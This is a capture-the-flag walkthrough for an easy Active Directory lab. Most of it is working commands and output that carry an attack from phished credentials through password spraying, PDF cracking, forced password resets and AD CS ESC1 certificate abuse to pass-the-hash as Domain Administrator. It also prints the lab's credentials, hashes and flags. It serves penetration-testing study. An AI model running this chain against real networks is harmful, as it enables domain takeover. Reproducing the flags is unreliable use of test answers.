+++
title = "Welcome - Walkthrough"
date = "2026-12-08"
author = "nvru"
description = "Walkthrough for the Welcome lab (Easy Windows / Active Directory)."
tags = [
  "ctf",
  "walkthrough",
  "windows",
  "active-directory",
  "smb",
  "rid-brute",
  "password-spray",
  "bloodhound",
  "bloodyad",
  "adcs",
  "esc1",
  "certipy",
  "evil-winrm",
  "easy"
]
draft = false
+++

## Overview

- **Platform:** HackSmarter
- **OS:** Windows Server / Active Directory
- **Difficulty:** `Easy`
- **Attacker IP:** `10.200.136.67`
- **Target Machine:** `10.1.67.66`
- **Hostname:** `DC01.WELCOME.local`
- **Domain:** `WELCOME.local`
- **Initial Credentials:** `e.hills:Il0vemyj0b2025!`

You are a member of the Hack Smarter Red Team. During a phishing engagement, credentials for the client's Active Directory environment were recovered. The objective was to enumerate the environment, elevate privileges, and demonstrate impact.

---

## Enumeration

### Port Scanning

#### RustScan

```bash
rustscan -a 10.1.67.66 -b 500 -- -Pn -sC -sV -A -oN nmap/init
```

#### Results

```text
PORT      STATE SERVICE       VERSION
53/tcp    open  domain        Simple DNS Plus
88/tcp    open  kerberos-sec  Microsoft Windows Kerberos
135/tcp   open  msrpc         Microsoft Windows RPC
139/tcp   open  netbios-ssn   Microsoft Windows netbios-ssn
389/tcp   open  ldap          Microsoft Windows Active Directory LDAP (Domain: WELCOME.local)
445/tcp   open  microsoft-ds?
464/tcp   open  kpasswd5?
593/tcp   open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
636/tcp   open  ssl/ldap      Microsoft Windows Active Directory LDAP (Domain: WELCOME.local)
3268/tcp  open  ldap          Active Directory Global Catalog
3269/tcp  open  ssl/ldap      Active Directory Global Catalog SSL
3389/tcp  open  ms-wbt-server Microsoft Terminal Services
5985/tcp  open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
9389/tcp  open  mc-nmf        .NET Message Framing
49664/tcp open  msrpc         Microsoft Windows RPC
...
Service Info: Host: DC01; OS: Windows; CPE: cpe:/o:microsoft:windows
```

The scan identified a Windows Domain Controller:

| Port    | Service    | Notes                        |
| ------- | ---------- | ---------------------------- |
| 53      | DNS        | Simple DNS Plus              |
| 88      | Kerberos   | Domain authentication        |
| 389/636 | LDAP/LDAPS | `WELCOME.local`              |
| 445     | SMB        | Signing enabled and required |
| 3389    | RDP        | `DC01.WELCOME.local`         |
| 5985    | WinRM      | HTTPAPI 2.0                  |
| 9389    | ADWS       | .NET Message Framing         |

The certificate also revealed `WELCOME-CA`, indicating AD CS was deployed.

I generated a hosts entry with NetExec.

```bash
nxc smb 10.1.67.66 --generate-hosts-file /etc/hosts
```

![Generate hosts file](/images/hsm/welcome/01.png)

---

## SMB Enumeration

I validated the phishing credentials against SMB.

```bash
nxc smb 10.1.67.66 -u 'e.hills' -p 'Il0vemyj0b2025!' --shares
```

The credentials were valid, and `e.hills` had read access to the `Human Resources` share.

![SMB shares](/images/hsm/welcome/02.png)

Since `IPC$` was also readable, I performed RID brute forcing to enumerate domain users.

```bash
nxc smb 10.1.67.66 -u 'e.hills' -p 'Il0vemyj0b2025!' --rid-brute
```

![RID brute force](/images/hsm/welcome/03.png)

![RID brute force continued](/images/hsm/welcome/04.png)

```text
HR
e.hills
j.crickets
e.blanch
i.park
j.johnson
a.harris
IT
svc_ca
svc_web
```

I tried password spraying the starting password across the discovered users, but it only worked for `e.hills`.

```bash
nxc smb 10.1.67.66 -u creds/users -p 'Il0vemyj0b2025!' --continue-on-success
```

![Password spray failed](/images/hsm/welcome/05.png)

---

## Human Resources Share

I connected to the share as `e.hills`.

```bash
smbclient "//10.1.67.66/Human Resources" -U 'WELCOME\e.hills'
```

The share contained PDF files.

![HR share contents](/images/hsm/welcome/06.png)

I downloaded all of them.

```text
mget *
```

![Downloaded files](/images/hsm/welcome/07.png)

Running `exiftool` on the files revealed author names.

![exiftool authors](/images/hsm/welcome/08.png)

The `Welcome Start Guide.pdf` was password-protected.

![Protected PDF](/images/hsm/welcome/09.png)

I converted it to a crackable hash with `pdf2john` and cracked it with John.

```bash
pdf2john 'Welcome Start Guide.pdf' > wsg.hash
john wsg.hash --wordlist=/usr/share/seclists/Passwords/Leaked-Databases/rockyou-75.txt
```

```text
humanresources
```

Inside the PDF was a default password.

![Default password in PDF](/images/hsm/welcome/10.png)

```text
Welcome2025!@
```

---

## Password Spray

I sprayed the discovered default password across the user list.

```bash
nxc smb 10.1.67.66 -u creds/users -p 'Welcome2025!@' --continue-on-success
```

It was valid for `a.harris`.

![Password spray hit](/images/hsm/welcome/11.png)

I authenticated over WinRM as `a.harris`.

```bash
evil-winrm-py -i 10.1.67.66 -u a.harris -p 'Welcome2025!@'
```

![WinRM as a.harris](/images/hsm/welcome/12.png)

The user flag was on `a.harris`'s desktop.

```powershell
type C:\Users\a.harris\desktop\user.txt
```

![User flag](/images/hsm/welcome/13.png)

---

## BloodHound

With valid credentials, I collected BloodHound data.

```bash
bloodhound-ce-python -d WELCOME.local -dc DC01.WELCOME.local -ns 10.1.67.66 --zip -c ALL -u e.hills -p 'Il0vemyj0b2025!'
```

![BloodHound collection](/images/hsm/welcome/14.png)

`e.hills` did not have useful outbound permissions.

![e.hills permissions](/images/hsm/welcome/15.png)

BloodHound showed that `i.park` (Helpdesk group) could force-change passwords for `svc_ca` and `svc_web`.

![i.park ForceChangePassword](/images/hsm/welcome/16.png)

It also showed that `j.johnson` and `a.harris` had `GenericAll` over `i.park` through HR group membership.

![GenericAll over i.park](/images/hsm/welcome/17.png)

---

## Privilege Escalation

### a.harris -> i.park

Since `a.harris` had control over `i.park`, I reset `i.park`'s password with BloodyAD.

```bash
bloodyAD --host '10.1.67.66' -d 'WELCOME.local' -u 'a.harris' -p 'Welcome2025!@' set password 'i.park' 'Password123!'
```

![Reset i.park password](/images/hsm/welcome/18.png)

### i.park -> svc_ca

As a member of Helpdesk, `i.park` could reset `svc_ca`'s password.

```bash
bloodyAD --host '10.1.67.66' -d 'WELCOME.local' -u 'i.park' -p 'Password123!' set password 'svc_ca' 'Password123!'
```

![Reset svc_ca password](/images/hsm/welcome/19.png)

### svc_ca -> Administrator (ESC1)

I enumerated AD CS with Certipy using the `svc_ca` account.

```bash
certipy find -u svc_ca@WELCOME.local -p 'Password123!' -dc-ip 10.1.67.66 -vulnerable
```

![Certipy find](/images/hsm/welcome/20.png)

Certipy reported vulnerable templates, including **ESC1**.

![ESC1 vulnerable template](/images/hsm/welcome/21.png)

I requested a certificate impersonating the domain Administrator.

```bash
certipy req -u 'svc_ca@welcome.local' -p 'Password123!' -dc-ip '10.1.67.66' -target 'DC01.WELCOME.local' -ca 'WELCOME-CA' -template 'ESC1' -upn 'administrator@welcome.local'
```

![Certificate issued](/images/hsm/welcome/22.png)

I authenticated with the issued PFX to retrieve the Administrator NT hash.

```bash
certipy auth -pfx administrator.pfx -dc-ip 10.1.67.66
```

![Certipy auth](/images/hsm/welcome/23.png)

```text
aad3b435b51404eeaad3b435b51404ee:0cf1b799460a39c852068b7c0574677a
```

I authenticated over WinRM as Administrator.

```bash
evil-winrm-py -i 10.1.67.66 -u administrator -H '0cf1b799460a39c852068b7c0574677a'
```

![WinRM as Administrator](/images/hsm/welcome/24.png)

The root flag was on the Administrator desktop.

```powershell
type C:\Users\Administrator\desktop\root.txt
```

![Root flag](/images/hsm/welcome/25.png)

> **Note:** If Evil-WinRM is unstable on this target, `wmiexec2` can be used as an alternative:
>
> ```bash
> pipx install git+https://github.com/ice-wzl/wmiexec2
> wmiexec.py WELCOME.local/Administrator@10.1.67.66 -hashes :0cf1b799460a39c852068b7c0574677a -no-pass -debug
> ```

---

## Tools

```bash
pipx install netexec evil-winrm-py bloodhound-ce certipy-ad bloodyAD
```

| Tool                   | Install / Reference                                    |
| ---------------------- | ------------------------------------------------------ |
| `rustscan`             | `cargo install rustscan`                               |
| `nmap`                 | https://github.com/nmap/nmap                           |
| `nxc` (NetExec)        | `pipx install netexec`                                 |
| `smbclient`            | System package (Samba); `man smbclient`                |
| `exiftool`             | System package; `man exiftool`                         |
| `pdf2john` / `john`    | https://github.com/openwall/john                       |
| `bloodhound-ce-python` | `pipx install bloodhound-ce`                           |
| `bloodyAD`             | `pipx install bloodyAD`                                |
| `certipy-ad`           | `pipx install certipy-ad`                              |
| `evil-winrm-py`        | `pipx install evil-winrm-py`                           |
| `wmiexec2`             | `pipx install git+https://github.com/ice-wzl/wmiexec2` |

---

## Credentials

```text
e.hills:Il0vemyj0b2025!                           # initial (phishing)
humanresources                                    # Welcome Start Guide.pdf password
Welcome2025!@                                      # default password from PDF
a.harris:Welcome2025!@                             # WinRM
i.park:Password123!                                # reset by a.harris
svc_ca:Password123!                                # reset by i.park
administrator:0cf1b799460a39c852068b7c0574677a     # NT hash (ESC1)
```

## Flags

```text
user:46fa545e76f2b279ca97bd2c7f39ba12
root:7fbb500e363e81691681f6880ed38631
```

---

## Summary

Phishing-provided domain credentials gave SMB access to a Human Resources share containing a password-protected onboarding PDF. Cracking the PDF exposed a default password that was still valid for another user, providing WinRM access. BloodHound revealed a short delegation chain: `a.harris` could control `i.park`, `i.park` could reset `svc_ca`, and `svc_ca` could abuse an AD CS ESC1 template. Requesting a certificate as Administrator yielded the Domain Admin hash and full domain compromise.
